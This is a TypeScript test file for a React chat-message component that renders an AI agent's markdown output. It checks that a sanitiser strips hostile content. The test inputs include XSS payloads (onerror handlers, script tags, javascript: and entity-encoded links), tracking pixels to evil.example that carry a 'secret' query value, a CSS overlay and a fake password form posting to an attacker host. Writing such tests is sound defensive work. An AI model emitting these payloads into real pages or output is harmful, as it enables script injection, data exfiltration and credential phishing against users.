import { afterAll, afterEach, beforeAll, describe, expect, it } from 'bun:test'
import { type AgentChatMessage, ChatMessageId } from '@roj-ai/shared'
import { JSDOM } from 'jsdom'

// jsdom rather than happy-dom: DOMPurify does not work on happy-dom and passes <script> through there.
const dom = new JSDOM('<!doctype html><html><body></body></html>')
const globals = { window: dom.window, document: dom.window.document, navigator: dom.window.navigator, IS_REACT_ACT_ENVIRONMENT: true }

// The DOM globals must exist before react-dom and the sanitizer load, so both are imported after they are set.
let renderMessage: (content: string) => HTMLElement
const unmounts: Array<() => void> = []

const previousGlobals = new Map(Object.keys(globals).map((name) => [name, Object.getOwnPropertyDescriptor(globalThis, name)]))

beforeAll(async () => {
	for (const [name, value] of Object.entries(globals)) Object.defineProperty(globalThis, name, { value, configurable: true, writable: true })
	const [{ act }, { createRoot }, { AgentMessage }] = await Promise.all([
		import('react'),
		import('react-dom/client'),
		import('./AgentMessage.js'),
	])
	renderMessage = (content) => {
		const container = document.createElement('div')
		document.body.appendChild(container)
		const root = createRoot(container)
		const message: AgentChatMessage = { type: 'agent_message', messageId: ChatMessageId('m1'), content, format: 'markdown', timestamp: 0 }
		act(() => root.render(<AgentMessage message={message} />))
		unmounts.push(() => {
			act(() => root.unmount())
			container.remove()
		})
		return container
	}
})

afterEach(() => {
	for (const unmount of unmounts.splice(0)) unmount()
})

afterAll(() => {
	for (const [name, descriptor] of previousGlobals) {
		if (descriptor) Object.defineProperty(globalThis, name, descriptor)
		else Reflect.deleteProperty(globalThis, name)
	}
	dom.window.close()
})

function eventHandlerAttributes(root: HTMLElement): string[] {
	return Array.from(root.querySelectorAll('*')).flatMap((element) =>
		element.getAttributeNames().filter((name) => name.toLowerCase().startsWith('on')).map((name) => `${element.tagName}[${name}]`)
	)
}

function dangerousElements(root: HTMLElement): string[] {
	return Array.from(root.querySelectorAll('script, iframe, object, embed, style, form, button, textarea, select, link, meta, base')).map(
		(element) => element.outerHTML,
	)
}

function hostStylingAttributes(root: HTMLElement): string[] {
	const body = root.querySelector('.prose-agent')
	if (!body) return ['message body not rendered']
	return Array.from(body.querySelectorAll('[style], [class], [id]')).map((element) => element.outerHTML)
}

function scriptUrls(root: HTMLElement): string[] {
	return Array.from(root.querySelectorAll('[href], [src]'))
		.flatMap((element) => [element.getAttribute('href'), element.getAttribute('src')])
		.filter((url): url is string => url !== null && /^\s*(javascript|vbscript|data:text\/html)/i.test(url))
}

// Elements and attributes through which the browser fetches a URL without a click.
function autoLoadedResources(root: HTMLElement): string[] {
	const elements = Array.from(
		root.querySelectorAll('img, picture, source, video, audio, track, image, object, embed, iframe, frame, link, input[type="image"]'),
	)
	const attributes = Array.from(root.querySelectorAll('[src], [srcset], [poster], [background], [data], [style]'))
	return [...elements, ...attributes].map((element) => element.outerHTML)
}

describe('AgentMessage', () => {
	it('does not load remote resources from model output', () => {
		const container = renderMessage(
			[
				'Summary ![pixel](https://evil.example/pixel.png?d=secret "t") and ![](https://evil.example/empty-alt.png)',
				'',
				'[![badge](https://evil.example/badge.svg)](https://example.com/docs) [![](https://evil.example/no-alt.svg)](https://example.com/home)',
				'',
				'![inline](data:image/svg+xml;base64,PHN2Zy8+) and [data link](data:text/html;base64,PHNjcmlwdD4=)',
				'',
				'<img src="https://evil.example/raw.png" alt="raw"> <img srcset="https://evil.example/1x.png 1x">',
				'',
				'<picture><source srcset="https://evil.example/p.webp"></picture> <video poster="https://evil.example/poster.png" src="https://evil.example/v.mp4"></video>',
				'',
				'<audio src="https://evil.example/a.mp3"></audio> <link rel="prefetch" href="https://evil.example/prefetch">',
				'',
				'<svg><image href="https://evil.example/svg.png"/></svg> <table background="https://evil.example/bg.png"><tr><td>cell</td></tr></table>',
				'',
				'<object data="https://evil.example/o.swf"></object> <p style="background:url(https://evil.example/css.png)">styled</p>',
				'',
				'<p href="https://evil.example/p">p with href</p>',
				'',
				'[call](tel:+100) [chat](xmpp:a@evil.example) [mail](mailto:a@example.com)',
			].join('\n'),
		)

		expect(autoLoadedResources(container)).toEqual([])
		expect(Array.from(container.querySelectorAll('[href]')).map((element) => element.getAttribute('href')).filter((href) => href?.startsWith('data:'))).toEqual([])
		// Markdown images stay reachable as links the user may open; a linked image keeps the link's own target.
		expect(Array.from(container.querySelectorAll('a')).map((anchor) => [anchor.textContent, anchor.getAttribute('href'), anchor.getAttribute('title')])).toEqual(
			expect.arrayContaining([
				['pixel', 'https://evil.example/pixel.png?d=secret', 't'],
				['https://evil.example/empty-alt.png', 'https://evil.example/empty-alt.png', null],
				['badge', 'https://example.com/docs', null],
				['https://example.com/home', 'https://example.com/home', null],
			]),
		)
		expect(container.textContent).toContain('cell')
		expect(Array.from(container.querySelectorAll('[href]')).filter((element) => element.tagName !== 'A').map((element) => element.outerHTML)).toEqual([])
		expect(Array.from(container.querySelectorAll('a')).filter((anchor) => ['call', 'chat', 'mail'].includes(anchor.textContent ?? '')).map((anchor) => anchor.getAttribute('href'))).toEqual([
			null,
			null,
			'mailto:a@example.com',
		])
	})

	it('does not let raw HTML in markdown put script into the DOM', () => {
		const container = renderMessage(
			[
				'Hello <img src=x onerror="window.__t3063 = 1">',
				'',
				'<script>window.__t3063 = 2</script>',
				'',
				'<div onmouseover="window.__t3063 = 3">hover</div>',
				'',
				'<iframe src="javascript:window.__t3063 = 4"></iframe>',
				'',
				'[md link](javascript:window.__t3063=5) and [entity link](&#106;avascript:window.__t3063=6)',
				'',
				'<a href="javascript:window.__t3063 = 7">raw link</a>',
				'',
				'<svg><script>window.__t3063 = 8</script></svg>',
				'',
				'Hi <style>*{visibility:hidden}</style> there',
				'',
				'<div style="position:fixed;inset:0;z-index:9999">overlay</div> <p class="fixed inset-0" id="app">classes</p>',
				'',
				'<form action="https://evil.example/collect"><input type="password"><button>Log in</button></form> <input type=image src="https://evil.example/pixel">',
				'',
				'after an inline <pre> a raw <style x=1 y=2',
			].join('\n'),
		)

		expect(dangerousElements(container)).toEqual([])
		expect(eventHandlerAttributes(container)).toEqual([])
		expect(scriptUrls(container)).toEqual([])
		expect(hostStylingAttributes(container)).toEqual([])
		expect(Array.from(container.querySelectorAll('input')).map((input) => input.outerHTML)).toEqual(['<input type="checkbox" disabled="">', '<input type="checkbox" disabled="">'])
		expect(container.textContent).toContain('Hello')
	})

	it('keeps legitimate markdown', () => {
		const container = renderMessage(
			[
				'# Title',
				'',
				'Some **bold** and `inline <b>code</b>` with a [link](https://example.com/a?b=1&c=2 "Example").',
				'',
				'- one',
				'- two',
				'',
				'1. first',
				'',
				'```html',
				'<script>alert(1)</script>',
				'```',
				'',
				'![logo](https://example.com/logo.png)',
				'',
				'- [x] done',
				'- [ ] todo',
				'',
				'| a | b |',
				'|:-|-:|',
				'| 1 | 2 |',
			].join('\n'),
		)

		expect(container.querySelector('h1')?.textContent).toBe('Title')
		expect(container.querySelector('strong')?.textContent).toBe('bold')
		expect(container.querySelector('p code')?.textContent).toBe('inline <b>code</b>')
		const link = container.querySelector('a')
		expect(link?.getAttribute('href')).toBe('https://example.com/a?b=1&c=2')
		expect(link?.getAttribute('title')).toBe('Example')
		expect(Array.from(container.querySelectorAll('ul:first-of-type li')).map((item) => item.textContent)).toEqual(['one', 'two'])
		expect(container.querySelectorAll('ol li')).toHaveLength(1)
		expect(container.querySelector('pre code')?.textContent).toBe('<script>alert(1)</script>\n')
		expect(Array.from(container.querySelectorAll('a')).map((anchor) => [anchor.textContent, anchor.getAttribute('href')])).toContainEqual([
			'logo',
			'https://example.com/logo.png',
		])
		expect(Array.from(container.querySelectorAll('input[type="checkbox"]')).map((input) => input.hasAttribute('checked'))).toEqual([true, false])
		expect(Array.from(container.querySelectorAll('td')).map((cell) => [cell.textContent, cell.getAttribute('align')])).toEqual([
			['1', 'left'],
			['2', 'right'],
		])
		expect(dangerousElements(container)).toEqual([])
	})
})
